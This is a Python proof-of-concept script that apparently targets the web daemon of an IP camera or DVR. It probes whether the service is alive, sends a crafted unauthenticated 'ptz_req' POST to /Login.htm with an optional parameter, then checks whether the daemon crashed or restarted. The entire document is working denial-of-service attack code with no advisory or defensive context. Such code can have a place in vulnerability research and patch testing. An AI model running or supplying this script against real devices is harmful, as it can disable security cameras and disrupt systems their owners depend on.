import socket
import sys
import time

TIMEOUT = 10


def send(host, port, payload, timeout=TIMEOUT):
    try:
        s = socket.create_connection((host, port), timeout=timeout)
    except OSError as e:
        return None, str(e)
    s.settimeout(timeout)
    try:
        s.sendall(payload)
        buf = b""
        while len(buf) < 200000:
            chunk = s.recv(16384)
            if not chunk:
                break
            buf += chunk
        return buf, None
    except Exception as e:
        return buf, str(e)
    finally:
        s.close()


def alive(host, port):
    reply, err = send(host, port,
                      f"GET / HTTP/1.0\r\nHost: {host}\r\n\r\n".encode())
    if err and not reply:
        return f"DEAD ({err})"
    body = reply.partition(b"\r\n\r\n")[2]
    return f"ALIVE ({len(body)} bytes)" if body else "EMPTY"


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        return 1

    target = sys.argv[1]
    param = ""

    # optional --param <direction>
    if "--param" in sys.argv:
        i = sys.argv.index("--param")
        if i + 1 < len(sys.argv):
            param = sys.argv[i + 1]

    host, _, p = target.rpartition(":")
    if not host:
        host, p = p, "80"
    try:
        port = int(p)
    except ValueError:
        print(f"[!] bad port in {target!r}")
        return 1

    print(f"[*] {host}:{port}")
    print(f"[*] before : {alive(host, port)}")

    body = f"command=ptz_req&req=start&channel=1"
    if param:
        body += f"&param={param}"
    data = body.encode()

    req = (
        f"POST /Login.htm HTTP/1.0\r\n"
        f"Host: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(data)}\r\n"
        f"Connection: close\r\n"
        f"\r\n"
    ).encode() + data

    print(f"[*] sending ptz_req (param={param or 'none'})")
    reply, err = send(host, port, req)

    if reply:
        status = reply.split(b"\r\n", 1)[0].decode("latin-1", "replace")
        rbody = reply.partition(b"\r\n\r\n")[2]
        print(f"[*] reply  : {status} | {len(rbody)} bytes")
        if b"404 File Not Found" in rbody:
            print("[!] 404 - branch not reached")
    else:
        print(f"[!] no reply ({err})")

    print("[*] waiting 10s")
    time.sleep(10)

    after = alive(host, port)
    print(f"[*] after  : {after}")

    if after.startswith("DEAD"):
        print("[+] daemon stopped answering")
    elif after.startswith("EMPTY"):
        print("[+] empty response - possible restart")
    else:
        print("[-] daemon survived")

    return 0


if __name__ == "__main__":
    sys.exit(main())
